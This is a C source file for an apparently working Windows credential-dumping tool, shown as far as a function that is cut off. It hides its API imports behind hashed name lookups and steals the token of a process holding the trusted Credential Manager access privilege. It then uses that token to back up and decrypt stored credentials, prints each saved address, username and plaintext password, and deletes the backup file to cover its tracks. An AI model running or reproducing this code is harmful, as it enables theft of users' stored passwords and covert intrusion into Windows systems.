#include "credman.h"

extern HANDLE hHeap;
extern HANDLE StdHandle;

//ntdll.dll
extern HMODULE hNtdll;

static pNtOpenFile NtOpenFile;
static pNtClose NtClose;
static pNtDeleteFile NtDeleteFile;
static pNtSetInformationThread NtSetInformationThread;
static pNtReadFile NtReadFile;
static pNtQueryInformationFile NtQueryInformationFile;
static pNtQueryInformationToken NtQueryInformationToken;
static pNtAdjustPrivilegesToken NtAdjustPrivilegesToken;
static pNtDuplicateToken NtDuplicateToken;
static pRtlAllocateAndInitializeSid RtlAllocateAndInitializeSid;
static pNtOpenProcess NtOpenProcess;
static pNtQuerySystemInformation NtQuerySystemInformation;
static pRtlFreeSid RtlFreeSid;
static pNtOpenProcessToken NtOpenProcessToken;
static pRtlQueryEnvironmentVariable_U RtlQueryEnvironmentVariable_U;
static pNtCreateFile NtCreateFile;
static pRtlGetCurrentDirectory_U RtlGetCurrentDirectory_U;
//ntdll.dll

//kernel32.dll
HeapAlloc_ pHeapAlloc;
HeapReAlloc_ pHeapReAlloc;
HeapFree_ pHeapFree;
HeapCreate_ pHeapCreate;
HeapDestroy_ pHeapDestroy;
ExitProcess_ pExitProcess;
static WriteFile_ pWriteFile;
//kernel32.dll

//advapi32.dll
static pCredBackupCredentials CredBackupCredentials;
static CheckTokenMembership_ pCheckTokenMembership;
static LookupPrivilegeValueW_ pLookupPrivilegeValueW;
static ConvertSidToStringSidA_ pConvertSidToStringSidA;
static LookupAccountSidA_ pLookupAccountSidA;
//advapi32.dll

//crypt32.dll
static CryptUnprotectData_ pCryptUnprotectData;
//crypt32.dll

static BOOL isAdmin(void)
{
	BOOL bSuccess = FALSE;
	SID_IDENTIFIER_AUTHORITY NtAuthority = SECURITY_NT_AUTHORITY;
	PSID AdministratorsGroup;
	NTSTATUS hStatus;

	hStatus = RtlAllocateAndInitializeSid(&NtAuthority, 2, SECURITY_BUILTIN_DOMAIN_RID, DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &AdministratorsGroup);
	if (hStatus != ERROR_SUCCESS)
		return bSuccess;

    pCheckTokenMembership(NULL, AdministratorsGroup, &bSuccess);

	RtlFreeSid(AdministratorsGroup);

	return bSuccess;
}

static BOOL WriteOutput(const void* lpBuffer, DWORD dwSize)
{
	DWORD bytesWritten = 0;
	if (!StdHandle || StdHandle == INVALID_HANDLE_VALUE || !lpBuffer || !dwSize)
		return FALSE;
	return pWriteFile(StdHandle, lpBuffer, dwSize, &bytesWritten, NULL) && bytesWritten == dwSize;
}

static void print_(LPCSTR lpString, DWORD dwSize)
{
	if (!lpString)
		return;
	if (!dwSize)
		dwSize = (DWORD)strlen(lpString);
	if (!dwSize)
		return;
	WriteOutput(lpString, dwSize);
}

static void PrintError(LPCSTR wsMsg, const NTSTATUS Status)
{
	CHAR szError[MAX_PATH];
	int n;

	if (!wsMsg)
		wsMsg = "[-] Error: ";

	n = sprintf_s(szError, MAX_PATH, "%s0x%08lX\n", wsMsg, (unsigned long)Status);
	if (n > 0)
		print_(szError, (DWORD)n);
}

static void wprint(LPCWSTR lpStr, DWORD dwSize)
{
	DWORD cbString;
	LPSTR lpString = NULL;

	do {
		if (!lpStr)
			break;
		if (!dwSize)
			dwSize = (DWORD)wcslen(lpStr);
		if (!dwSize)
			break;

		cbString = WideCharToMultiByte(CP_UTF8, 0, lpStr, (int)dwSize, NULL, 0, NULL, NULL);
		if (!cbString)
			break;

		lpString = MemAlloc(cbString);
		if (!lpString)
			break;

		if (!WideCharToMultiByte(CP_UTF8, 0, lpStr, (int)dwSize, lpString, (int)cbString, NULL, NULL))
			break;

		WriteOutput(lpString, cbString);
	} while (FALSE);

	if (lpString)
		MemFree(lpString);
}

static NTSTATUS get_process_with_priviledge(const HANDLE PID, LPCWSTR lpPriviledgeName, const BOOL bDuplicate, HANDLE* TokenOut)
{
	DWORD Status = NO_ERROR, i = 0;
	HANDLE hProc = NULL, hToken = NULL, hDupToken = NULL;
	OBJECT_ATTRIBUTES ObjectAttr, ObjectDuplicate;
	ULONG uReturnLen = 0;
	PTOKEN_PRIVILEGES pTokenPrivileges = NULL;
	BOOL bFound = FALSE;
	SECURITY_QUALITY_OF_SERVICE Qos;
	ACCESS_MASK ProcDesiredAccess = TOKEN_QUERY;
	LUID RequiredLUID;
	TOKEN_PRIVILEGES tp;
	CLIENT_ID cID;

	do {
		if (!PID || !lpPriviledgeName || !TokenOut) {
			Status = ERROR_INVALID_PARAMETER;
			break;
		}

		*TokenOut = NULL;
		cID.UniqueProcess = (PVOID)PID;
		cID.UniqueThread = NULL;

		ObjectAttr.Length = sizeof(OBJECT_ATTRIBUTES);
		ObjectAttr.Attributes = 0;
		ObjectAttr.ObjectName = ObjectAttr.RootDirectory = ObjectAttr.SecurityDescriptor = ObjectAttr.SecurityQualityOfService = NULL;

		Status = NtOpenProcess(&hProc, PROCESS_QUERY_LIMITED_INFORMATION, &ObjectAttr, &cID);
		if (Status != ERROR_SUCCESS)
			break;

		if (bDuplicate)
			ProcDesiredAccess |= TOKEN_DUPLICATE;

		Status = NtOpenProcessToken(hProc, ProcDesiredAccess, &hToken);
		if (Status != NO_ERROR)
			break;

		Status = NtQueryInformationToken(hToken, TokenPrivileges, NULL, 0, &uReturnLen);
		if (Status != STATUS_BUFFER_TOO_SMALL)
			break;

		pTokenPrivileges = MemAlloc(uReturnLen);
		if (!pTokenPrivileges) {
			Status = GetLastError();
			break;
		}

		Status = NtQueryInformationToken(hToken, TokenPrivileges, pTokenPrivileges, uReturnLen, &uReturnLen);
		if (Status != ERROR_SUCCESS)
			break;

		if (!pLookupPrivilegeValueW(NULL, lpPriviledgeName, &RequiredLUID)) {
			Status = GetLastError();
			break;
		}

		for (i = 0; i < pTokenPrivileges->PrivilegeCount; i++)
		{
			if ((pTokenPrivileges->Privileges[i].Luid.HighPart != RequiredLUID.HighPart) || (pTokenPrivileges->Privileges[i].Luid.LowPart != RequiredLUID.LowPart))
				continue;

			bFound = TRUE;

			if (bDuplicate) {
				Qos.Length = sizeof(SECURITY_QUALITY_OF_SERVICE);
				Qos.ImpersonationLevel = SecurityImpersonation;
				Qos.ContextTrackingMode = SECURITY_DYNAMIC_TRACKING;
				Qos.EffectiveOnly = FALSE;

				ObjectDuplicate.Length = sizeof(OBJECT_ATTRIBUTES);
				ObjectDuplicate.RootDirectory = ObjectDuplicate.ObjectName = ObjectDuplicate.SecurityDescriptor = NULL;
				ObjectDuplicate.Attributes = 0;
				ObjectDuplicate.SecurityQualityOfService = &Qos;

				Status = NtDuplicateToken(hToken, TOKEN_IMPERSONATE | TOKEN_QUERY | TOKEN_ADJUST_PRIVILEGES, &ObjectDuplicate, FALSE, TokenImpersonation, &hDupToken);
				if (Status != ERROR_SUCCESS)
					break;

				tp.PrivilegeCount = 1;
				tp.Privileges[0].Luid = pTokenPrivileges->Privileges[i].Luid;
				tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;

				Status = NtAdjustPrivilegesToken(hDupToken, FALSE, &tp, sizeof(TOKEN_PRIVILEGES), NULL, NULL);
				if (Status == ERROR_SUCCESS)
					*TokenOut = hDupToken;
			} else {
				*TokenOut = hToken;
				hToken = NULL;
				Status = ERROR_SUCCESS;
			}
			break;
		}

	} while (FALSE);

	if (pTokenPrivileges)
		MemFree(pTokenPrivileges);

	if (hToken)
		NtClose(hToken);

	if (hProc)
		NtClose(hProc);

	if (Status != ERROR_SUCCESS && hDupToken) {
		NtClose(hDupToken);
		hDupToken = NULL;
	}

	if (!bFound)
		Status = ERROR_NOT_FOUND;

	return Status;
}

static NTSTATUS FindCredmanToken(HANDLE* TokenOut)
{
	PSYSTEM_PROCESS_INFORMATION pProcesses = NULL, ProcBackup = NULL, pCurrent = NULL;
	HANDLE hToken = NULL, hTmp = NULL;
	ULONG uLen = 0, uRetlen = 0;
	PTPROCESS tList = NULL;
	DWORD dwEntries = 0, dwCap = 0, i;
	NTSTATUS Status = ERROR_NOT_FOUND;

	do {
		if (!TokenOut) {
			Status = ERROR_INVALID_PARAMETER;
			break;
		}
		*TokenOut = NULL;

		Status = NtQuerySystemInformation(SystemProcessInformation, NULL, 0, &uLen);
		if (Status != STATUS_INFO_LENGTH_MISMATCH)
			break;
		uLen += 0x1000;

		pProcesses = MemAlloc(uLen);
		if (!pProcesses) {
			Status = GetLastError();
			break;
		}
		ProcBackup = pProcesses;

		Status = NtQuerySystemInformation(SystemProcessInformation, pProcesses, uLen, &uRetlen);
		if (Status != ERROR_SUCCESS)
			break;

		dwCap = 64;
		tList = MemAlloc(sizeof(TPROCESS) * dwCap);
		if (!tList) {
			Status = GetLastError();
			break;
		}

		pCurrent = pProcesses;
		for (;;) {
			do {
				if (!pCurrent->ImageName.Buffer || !pCurrent->ImageName.Length || !pCurrent->ProcessId)
					break;
				if (wcsstr(pCurrent->ImageName.Buffer, L".exe") == NULL)
					break;
				if (wcsncmp(pCurrent->ImageName.Buffer, ws_lsass, pCurrent->ImageName.Length / sizeof(WCHAR)) == 0)
					break;
				if (wcsncmp(pCurrent->ImageName.Buffer, ws_smss, pCurrent->ImageName.Length / sizeof(WCHAR)) == 0)
					break;

				Status = get_process_with_priviledge((HANDLE)pCurrent->ProcessId, szSeTrustedCredmanAccessPrivilege, FALSE, &hTmp);
				if (Status != ERROR_SUCCESS || !hTmp)
					break;
				NtClose(hTmp);
				hTmp = NULL;

				if (dwEntries == dwCap) {
					DWORD newCap = dwCap * 2;
					PTPROCESS n = MemAlloc(sizeof(TPROCESS) * newCap);
					if (!n)
						break;
					memcpy(n, tList, sizeof(TPROCESS) * dwEntries);
					MemFree(tList);
					tList = n;
					dwCap = newCap;
				}

				tList[dwEntries].Pid = (HANDLE)pCurrent->ProcessId;
				tList[dwEntries].ProcessName = pCurrent->ImageName.Buffer;
				tList[dwEntries].ProcessLength = pCurrent->ImageName.Length;
				dwEntries++;
			} while (FALSE);

			if (pCurrent->NextEntryOffset == 0)
				break;
			pCurrent = (PSYSTEM_PROCESS_INFORMATION)((BYTE*)pCurrent + pCurrent->NextEntryOffset);
		}

		Status = ERROR_NOT_FOUND;
		for (i = 0; i < dwEntries; i++) {
			if (wcsncmp(tList[i].ProcessName, ws_winlogon, tList[i].ProcessLength / sizeof(WCHAR)) == 0)
				continue;
			Status = get_process_with_priviledge(tList[i].Pid, szSeTrustedCredmanAccessPrivilege, TRUE, &hToken);
			if (Status == ERROR_SUCCESS && hToken)
				break;
			hToken = NULL;
		}

		if (!hToken) {
			for (i = 0; i < dwEntries; i++) {
				Status = get_process_with_priviledge(tList[i].Pid, szSeTrustedCredmanAccessPrivilege, TRUE, &hToken);
				if (Status == ERROR_SUCCESS && hToken)
					break;
				hToken = NULL;
			}
		}

	} while (FALSE);

	if (hTmp)
		NtClose(hTmp);
	if (tList)
		MemFree(tList);
	if (ProcBackup)
		MemFree(ProcBackup);
	if (hToken)
		*TokenOut = hToken;

	return hToken ? ERROR_SUCCESS : Status;
}

static NTSTATUS DeleteFileFromDisk(LPCWSTR lpFile)
{
	WCHAR wsFilePath[MAX_PATH + 1];
	OBJECT_ATTRIBUTES ObjectAttr;
	UNICODE_STRING uPath;
	NTSTATUS Status;

	do {

		wcscpy(wsFilePath, ws_NtPathStart);
		wcscat(wsFilePath, lpFile);

		uPath.Buffer = wsFilePath;
		uPath.Length = (USHORT)(wcslen(wsFilePath) * sizeof(WCHAR));
		uPath.MaximumLength = uPath.Length + sizeof(WCHAR);

		InitializeObjectAttributes(&ObjectAttr, &uPath, OBJ_CASE_INSENSITIVE, NULL, NULL);

		Status = NtDeleteFile(&ObjectAttr);

	} while (FALSE);

	return Status;
}

static NTSTATUS ReadFileFromDisk(LPCWSTR lpFilePath, LPVOID* lpData, DWORD* dwDataLen)
{
	IO_STATUS_BLOCK IoStatusBlock, IoStatusBlockQuery, IoStatusBlockRead;
	OBJECT_ATTRIBUTES ObjectAttributes;
	FILE_STANDARD_INFORMATION fileInfo;
	LPVOID lpFileData = NULL;
	NTSTATUS Status;
	DWORD dwReaden = 0, dwFileLen;
	HANDLE hFile = NULL;
	UNICODE_STRING uPath;

	WCHAR wsFilePath[MAX_PATH + 1];

	do {

		wcscpy(wsFilePath, ws_NtPathStart);
		wcscat(wsFilePath, lpFilePath);

		uPath.Buffer = wsFilePath;
		uPath.Length = (USHORT)(wcslen(wsFilePath) * sizeof(WCHAR));
		uPath.MaximumLength = uPath.Length + sizeof(WCHAR);
		
		InitializeObjectAttributes(&ObjectAttributes, &uPath, OBJ_CASE_INSENSITIVE, NULL, NULL);

		Status = NtOpenFile(&hFile, SYNCHRONIZE | FILE_READ_DATA, &ObjectAttributes, &IoStatusBlock, FILE_SHARE_READ | FILE_SHARE_WRITE, FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT);
		if (Status != ERROR_SUCCESS)
			break;

		Status = NtQueryInformationFile(hFile, &IoStatusBlockQuery, &fileInfo, sizeof(FILE_STANDARD_INFORMATION), FileStandardInformation);
		if (Status != ERROR_SUCCESS || fileInfo.EndOfFile.QuadPart == 0)
			break;

		dwFileLen = (DWORD)fileInfo.EndOfFile.QuadPart;
		if (!dwFileLen) {
			Status = ERROR_EMPTY;
			break;
		}

		lpFileData = MemAlloc(dwFileLen);
		if (!lpFileData) {
			Status = GetLastError();
			break;
		}

		Status = NtReadFile(hFile, NULL, NULL, NULL, &IoStatusBlockRead, lpFileData, dwFileLen, NULL, NULL);
		if (Status != ERROR_SUCCESS) {
			Status = GetLastError();
			break;
		}

	} while (FALSE);

	if (hFile)
		NtClose(hFile);

	if (Status == ERROR_SUCCESS) {
		*lpData = lpFileData;
		*dwDataLen = dwFileLen;
	}
	else {
		if (lpFileData)
			MemFree(lpFileData);
	}

	return Status;
}

static NTSTATUS QueryEnvironVariable(LPWSTR lpName, LPWSTR* lpValue, DWORD* cbValue) 
{
	UNICODE_STRING VariableName, VariableValue;
	LPWSTR lpVariableValue = NULL;
	unsigned int cbName, cbVariableValue;
	NTSTATUS Status = ERROR_NOT_FOUND;

	do {

		cbName = wcslen(lpName);
		if (!cbName)
			break;

		VariableName.Buffer = lpName;
		VariableName.Length = (USHORT)(cbName * sizeof(WCHAR));
		VariableName.MaximumLength = VariableName.Length + sizeof(WCHAR);

		cbVariableValue = MAX_PATH * sizeof(WCHAR);

		lpVariableValue = MemAlloc(cbVariableValue + sizeof(WCHAR));
		if (!lpVariableValue) {
			Status = GetLastError();
			break;
		}

		VariableValue.Buffer = lpVariableValue;
		VariableValue.Length = cbVariableValue;
		VariableValue.MaximumLength = VariableValue.Length + sizeof(WCHAR);

		Status = RtlQueryEnvironmentVariable_U(NULL, &VariableName, &VariableValue);
		if (Status != ERROR_SUCCESS)
			break;

		*lpValue = lpVariableValue;
		*cbValue = VariableValue.Length;

	} while (FALSE);

	if (Status != ERROR_SUCCESS && lpVariableValue)
		MemFree(lpVariableValue);

	return Status;
}

/*
	DWORD Status = NO_ERROR, cbCryptedCreds = 0, cbSys = 0, cbRandomFile = 0, dwHashNow = 0, cbTargetAlias = 0, cbUnkData = 0,
		cbComment = 0, cbCredentialBlob = 0, cbUserName = 0, cbName = 0, cbcUserName = 0, cbcPasw = 0;
	PCRED_BACKUP_FILE_HEADER pCred = NULL;
	PKULL_M_CRED_BLOB pCredBlob = NULL;
	LPWSTR lpSys = NULL, wsRandomFile = NULL, uBuffer = NULL, lpTargetName = NULL, lpTargetAlias = NULL, lpUserName = NULL,
		lpUnkData = NULL, lpComment = NULL;
	LPSTR szRandomFile = NULL, szFullRandomFile = NULL, lpName = NULL, lpNameBk = NULL, lpcUserName = NULL, lpcPasw = NULL;
	TOKEN_USER* pToken = NULL;
	ULONG uRequiredSize = 0, uReturnLen = 0;
	HANDLE hProc = NULL, hUserToken = NULL;
	OBJECT_ATTRIBUTES ObjectAttr;
	LPVOID lpCryptedCreds = NULL, lpCredentialBlob = NULL;
*/

static BOOL BlobHasRange(const BYTE* base, DWORD total, const BYTE* ptr, DWORD size)
{
	ULONG_PTR start;
	ULONG_PTR end;
	if (!base || !ptr)
		return FALSE;
	start = (ULONG_PTR)ptr - (ULONG_PTR)base;
	if (start > total)
		return FALSE;
	end = start + (ULONG_PTR)size;
	if (end < start || end > total)
		return FALSE;
	return TRUE;
}

static NTSTATUS DecryptCredManager(const HANDLE hUserToken, LPCWSTR lpCredsPath, DWORD* pCredCount)
{
	LPWSTR lpTargetName = NULL, lpUnkData = NULL, lpComment = NULL, lpTargetAlias = NULL, lpUserName = NULL;
	DWORD cbCredData = 0, cbUnkData = 0, cbComment = 0, cbTargetAlias = 0, cbUserName = 0, cbCredentialBlob = 0;
	PKULL_M_CRED_BLOB CredentialBlob = NULL;
	DATA_BLOB DataOut = { 0 }, DataIn = { 0 };
	LPVOID lpCredData = NULL;
	LPVOID lpCredentialBlob = NULL;
	BOOL bDeleteFile = FALSE;
	unsigned int sSize;
	NTSTATUS Status = ERROR_SUCCESS;
	DWORD localCount = 0;

	do {
		if (pCredCount)
			*pCredCount = 0;

		if (!CredBackupCredentials(hUserToken, lpCredsPath, NULL, 0, 0)) {
			Status = (NTSTATUS)GetLastError();
			break;
		}

		bDeleteFile = TRUE;

		Status = ReadFileFromDisk(lpCredsPath, &lpCredData, &cbCredData);
		if (Status != ERROR_SUCCESS)
			break;

		Status = DeleteFileFromDisk(lpCredsPath);
		if (Status == ERROR_SUCCESS)
			bDeleteFile = FALSE;
		/* Continue even if delete fails; we'll try cleanup in finally. */

		if (cbCredData < sizeof(CRED_BACKUP_FILE_HEADER)) {
			Status = STATUS_BUFFER_TOO_SMALL;
			break;
		}

		DataIn.pbData = (BYTE*)lpCredData;
		DataIn.cbData = cbCredData;

		if (!pCryptUnprotectData(&DataIn, NULL, NULL, NULL, NULL, CRYPTPROTECT_UI_FORBIDDEN, &DataOut)) {
			Status = (NTSTATUS)GetLastError();
			break;
		}

		MemFree(lpCredData);
		lpCredData = NULL;

		if (DataOut.cbData < sizeof(CRED_BACKUP_FILE_HEADER) + sizeof(KULL_M_CRED_BLOB)) {
			Status = STATUS_BUFFER_TOO_SMALL;
			break;
		}

		CredentialBlob = (PKULL_M_CRED_BLOB)((ULONG_PTR)DataOut.pbData + sizeof(CRED_BACKUP_FILE_HEADER));
		if (!CredentialBlob->credSize) {
			Status = ERROR_NOT_FOUND;
			break;
		}

		while (1) {
			BYTE* base = DataOut.pbData;
			BYTE* blob = (BYTE*)CredentialBlob;
			DWORD blobSize = CredentialBlob->credSize;
			DWORD cbField;

			if (!BlobHasRange(base, DataOut.cbData, blob, sizeof(KULL_M_CRED_BLOB)))
				break;
			if (blobSize < sizeof(KULL_M_CRED_BLOB) || !BlobHasRange(base, DataOut.cbData, blob, blobSize))
				break;

			sSize = 0;
			lpTargetName = (LPWSTR)((ULONG_PTR)CredentialBlob + FIELD_OFFSET(KULL_M_CRED_BLOB, TargetName));
			if (!BlobHasRange(base, DataOut.cbData, (BYTE*)lpTargetName, CredentialBlob->dwTargetName + sizeof(DWORD)))
				break;
			cbField = CredentialBlob->dwTargetName;

			cbUnkData = *(PDWORD)((ULONG_PTR)lpTargetName + cbField);
			lpUnkData = (LPWSTR)((ULONG_PTR)lpTargetName + cbField + sizeof(DWORD));
			if (!BlobHasRange(base, DataOut.cbData, (BYTE*)lpUnkData, cbUnkData + sizeof(DWORD)))
				break;

			cbComment = *(PDWORD)((ULONG_PTR)lpUnkData + cbUnkData);
			lpComment = (LPWSTR)((ULONG_PTR)lpUnkData + cbUnkData + sizeof(DWORD));
			if (!BlobHasRange(base, DataOut.cbData, (BYTE*)lpComment, cbComment + sizeof(DWORD)))
				break;

			cbTargetAlias = *(PDWORD)((ULONG_PTR)lpComment + cbComment);
			lpTargetAlias = (LPWSTR)((ULONG_PTR)lpComment + cbComment + sizeof(DWORD));
			if (!BlobHasRange(base, DataOut.cbData, (BYTE*)lpTargetAlias, cbTargetAlias + sizeof(DWORD)))
				break;

			cbUserName = *(PDWORD)((ULONG_PTR)lpTargetAlias + cbTargetAlias);
			lpUserName = (LPWSTR)((ULONG_PTR)lpTargetAlias + cbTargetAlias + sizeof(DWORD));
			if (!BlobHasRange(base, DataOut.cbData, (BYTE*)lpUserName, cbUserName + sizeof(DWORD)))
				break;

			cbCredentialBlob = *(PDWORD)((ULONG_PTR)lpUserName + cbUserName);
			lpCredentialBlob = (PBYTE)lpUserName + cbUserName + sizeof(DWORD);
			if (!BlobHasRange(base, DataOut.cbData, (BYTE*)lpCredentialBlob, cbCredentialBlob))
				break;

			if (cbField >= (DWORD)(wcslen(ws_DomainTarget) * sizeof(WCHAR)) && wcsncmp(lpTargetName, ws_DomainTarget, wcslen(ws_DomainTarget)) == 0)
				sSize = (unsigned int)wcslen(ws_DomainTarget);
			else if (cbField >= (DWORD)(wcslen(ws_DomainName) * sizeof(WCHAR)) && wcsncmp(lpTargetName, ws_DomainName, wcslen(ws_DomainName)) == 0)
				sSize = (unsigned int)wcslen(ws_DomainName);

			if (sSize) {
				lpTargetName += sSize;
				cbField -= (sSize * sizeof(WCHAR));
			}

			print_("Address: ", 0);
			if (cbField >= sizeof(WCHAR))
				wprint(lpTargetName, (cbField / sizeof(WCHAR)) - 1);
			print_("\n", 0);

			print_("User: ", 0);
			if (cbUserName >= sizeof(WCHAR))
				wprint(lpUserName, (cbUserName / sizeof(WCHAR)) - 1);
			print_("\n", 0);

			print_("Password: ", 0);
			if (cbCredentialBlob)
				wprint((LPCWSTR)lpCredentialBlob, cbCredentialBlob / sizeof(WCHAR));
			print_("\n\n", 0);

			localCount++;

			CredentialBlob = (PKULL_M_CRED_BLOB)((ULONG_PTR)CredentialBlob + blobSize);
			if ((ULONG_PTR)CredentialBlob + sizeof(KULL_M_CRED_BLOB) > (ULONG_PTR)base + DataOut.cbData)
				break;
			if (CredentialBlob->credSize == 0)
				break;
		}

		if (localCount == 0)
			Status = ERROR_NOT_FOUND;
		else
			Status = ERROR_SUCCESS;

	} while (FALSE);

	if (pCredCount)
		*pCredCount = localCount;

	if (DataOut.pbData)
		LocalFree(DataOut.pbData);

	if (lpCredData)
		MemFree(lpCredData);

	if (bDeleteFile)
		DeleteFileFromDisk(lpCredsPath);

	return Status;
}

BOOL bResolveFunctions(void)
{
	BOOL bRet = FALSE;
	HANDLE hAdvapi32, hCrypt32, hKernel32;

	do {

		if (!bInitResolve())
			break;
		
		NtOpenFile = (pNtOpenFile)resolve_function(hNtdll, 0x726CE1C9C29C5019); //NtOpenFile
		NtClose = (pNtClose)resolve_function(hNtdll, 0xD0AB8B8E133D); //NtClose
		NtDeleteFile = (pNtDeleteFile)resolve_function(hNtdll, 0xC12A9D23D914861A); //NtDeleteFile
		NtSetInformationThread = (pNtSetInformationThread)resolve_function(hNtdll, 0xB788744854212E31); //NtSetInformationThread
		NtReadFile = (pNtReadFile)resolve_function(hNtdll, 0x726CE1E42E979AE3); //NtReadFile
		NtQueryInformationFile = (pNtQueryInformationFile)resolve_function(hNtdll, 0x779A8B4725F863); //NtQueryInformationFile
		NtQueryInformationToken = (pNtQueryInformationToken)resolve_function(hNtdll, 0xF6AEBF42CE5A244); //NtQueryInformationToken
		NtAdjustPrivilegesToken = (pNtAdjustPrivilegesToken)resolve_function(hNtdll, 0x9B44E0896921F9CD); //NtAdjustPrivilegesToken
		NtDuplicateToken = (pNtDuplicateToken)resolve_function(hNtdll, 0xD704DDB93000ECC3); //NtDuplicateToken
		RtlAllocateAndInitializeSid = (pRtlAllocateAndInitializeSid)resolve_function(hNtdll, 0x986BB2B735F62CE1); //RtlAllocateAndInitializeSid
		NtOpenProcess = (pNtOpenProcess)resolve_function(hNtdll, 0xE6BBE3E35003C058); //NtOpenProcess
		NtQuerySystemInformation = (pNtQuerySystemInformation)resolve_function(hNtdll, 0xF1F98FB8EE4F73A8); //NtQuerySystemInformation
		RtlFreeSid = (pRtlFreeSid)resolve_function(hNtdll, 0x726D8BB512EE8FD9); //RtlFreeSid
		NtOpenProcessToken = (pNtOpenProcessToken)resolve_function(hNtdll, 0xE8DF6F357BD07459); //NtOpenProcessToken
		RtlQueryEnvironmentVariable_U = (pRtlQueryEnvironmentVariable_U)resolve_function(hNtdll, 0xC6229914E517CD5C); //RtlQueryEnvironmentVariable_U
		NtCreateFile = (pNtCreateFile)resolve_function(hNtdll, 0xC12A834815A5ECDB); //NtCreateFile
		RtlGetCurrentDirectory_U = (pRtlGetCurrentDirectory_U)resolve_function(hNtdll, 0xBAA3972B262B7D23); //RtlGetCurrentDirectory_U

		if (!NtOpenFile || !NtClose || !NtDeleteFile || !NtSetInformationThread || !NtReadFile || !NtQueryInformationFile || !RtlGetCurrentDirectory_U ||
			!NtQueryInformationToken || !NtAdjustPrivilegesToken || !NtDuplicateToken || !RtlAllocateAndInitializeSid || !NtCreateFile ||
			!NtOpenProcess || !NtQuerySystemInformation || !RtlFreeSid || !NtOpenProcessToken || !RtlQueryEnvironmentVariable_U)
			break;

		hKernel32 = ModuleBaseAddress(0xD537E9367040EE75); //kernel32.dll
		if (!hKernel32)
			break;

		pHeapAlloc = (HeapAlloc_)resolve_function(hKernel32, 0x377A1841FFD670E); //HeapAlloc
		pHeapReAlloc = (HeapReAlloc_)resolve_function(hKernel32, 0xBFE613111E31C125); //HeapReAlloc
		pHeapFree = (HeapFree_)resolve_function(hKernel32, 0x1AE5DD374893C5); //HeapFree
		pHeapCreate = (HeapCreate_)resolve_function(hKernel32, 0x726BD20824BD1D77); //HeapCreate
		pHeapDestroy = (HeapDestroy_)resolve_function(hKernel32, 0xBFE6130CEC0FB46D); //HeapDestroy
		pExitProcess = (ExitProcess_)resolve_function(hKernel32, 0xBFD8EC92B769339E); //ExitProcess
		pWriteFile = (WriteFile_)resolve_function(hKernel32, 0x377B537663CECB0); //WriteFile

		if (!pHeapAlloc || !pHeapReAlloc || !pHeapFree || !pHeapCreate || !pHeapDestroy || !pExitProcess ||
			!pWriteFile)
			break;

		hAdvapi32 = LdrLoadDll(ws_advapi32, FALSE);
		if (!hAdvapi32)
			break;

		CredBackupCredentials = (pCredBackupCredentials)resolve_function(hAdvapi32, 0x50A02181B65B7B07); //CredBackupCredentials
		pCheckTokenMembership = (CheckTokenMembership_)resolve_function(hAdvapi32, 0xAAB960B9FEDA76F0); //CheckTokenMembership
		pLookupPrivilegeValueW = (LookupPrivilegeValueW_)resolve_function(hAdvapi32, 0xF17256B7BBAE6E9A); //LookupPrivilegeValueW
		pConvertSidToStringSidA = (ConvertSidToStringSidA_)resolve_function(hAdvapi32, 0x6A77CD0099A22DC1); //ConvertSidToStringSidA
		pLookupAccountSidA = (LookupAccountSidA_)resolve_function(hAdvapi32, 0x33E51D10BC518D2D); //LookupAccountSidA

		if (!CredBackupCredentials || !pCheckTokenMembership || !pLookupPrivilegeValueW ||
			!pConvertSidToStringSidA || !pLookupAccountSidA)
			break;

		hCrypt32 = LdrLoadDll(ws_crypt32, FALSE);
		if (!hCrypt32)
			break;

		pCryptUnprotectData = (CryptUnprotectData_)resolve_function(hCrypt32, 0xA431D346872258B5); //CryptUnprotectData
		if (!pCryptUnprotectData)
			break;

		bRet = TRUE;

	} while (FALSE);

	return bRet;
}

NTSTATUS doBackup(LPCWSTR lpFile)
{
	PSYSTEM_PROCESS_INFORMATION pProcesses = NULL, ProcBackup = NULL, pCurrent = NULL;
	HANDLE hProc = NULL, hUserToken = NULL, hFile = NULL;
	BOOL bRevert = FALSE, bAllreadyImpersonated;
	DWORD cbUserName, cbDomainName, dwLastSid = 0, cbSystemRoot = 0, dwChars, cbCurrentDirectory;
	DWORD dwTotalCreds = 0;
	IO_STATUS_BLOCK IoStatusBlock;
	PIMPERSONATED Impersonated = NULL;
	SID_NAME_USE snu = SidTypeUser;
	LPWSTR lpSystemRoot = NULL;
	OBJECT_ATTRIBUTES ObjectAttr;
	ULONG uLen = 0, uRetlen = 0;
	HANDLE hToken = NULL, hSetToken;
	UNICODE_STRING uPath;
	PTOKEN_USER pToken = NULL;
	ULONG uReturnLen;
	CLIENT_ID clientID;
	NTSTATUS Status = ERROR_SUCCESS;
	LPSTR CurrentSID = NULL;
	unsigned int i;
	CHAR lpErrorMessage[MAX_PATH];
	CHAR lpUser[UNLEN + 1];
	CHAR lpDomainName[DNLEN + 1];
	WCHAR lpCredsPath[MAX_PATH * 2];
	WCHAR szFilePath[MAX_PATH * 2];
	WCHAR lpCurrentDirectory[MAX_PATH * 2];

	do {

		if (lpFile) {
			cbCurrentDirectory = RtlGetCurrentDirectory_U((MAX_PATH * 2 - 1) * sizeof(WCHAR), lpCurrentDirectory);
			if (!cbCurrentDirectory || cbCurrentDirectory >= ((MAX_PATH * 2 - 1) * sizeof(WCHAR))) {
				Status = ERROR_BUFFER_OVERFLOW;
				break;
			}
			lpCurrentDirectory[cbCurrentDirectory / sizeof(WCHAR)] = L'\0';

			szFilePath[0] = L'\0';
			wcscat(szFilePath, ws_NtPathStart);
			wcscat(szFilePath, lpCurrentDirectory);
			if (lpFile[0] != L'\\' && !(lpFile[0] && lpFile[1] == L':')) {
				wcscat(szFilePath, FolderSeparator);
			}
			wcscat(szFilePath, lpFile);

			uPath.Buffer = szFilePath;
			uPath.Length = (USHORT)(wcslen(szFilePath) * sizeof(WCHAR));
			uPath.MaximumLength = uPath.Length + sizeof(WCHAR);

			InitializeObjectAttributes(&ObjectAttr, &uPath, OBJ_CASE_INSENSITIVE, NULL, NULL);

			Status = NtCreateFile(&hFile, SYNCHRONIZE | FILE_WRITE_DATA | DELETE, &ObjectAttr, &IoStatusBlock, NULL, FILE_ATTRIBUTE_NORMAL, 0, FILE_SUPERSEDE, FILE_SYNCHRONOUS_IO_NONALERT | FILE_NON_DIRECTORY_FILE, 0, 0);
			if (Status != NO_ERROR)
				break;

			StdHandle = hFile;
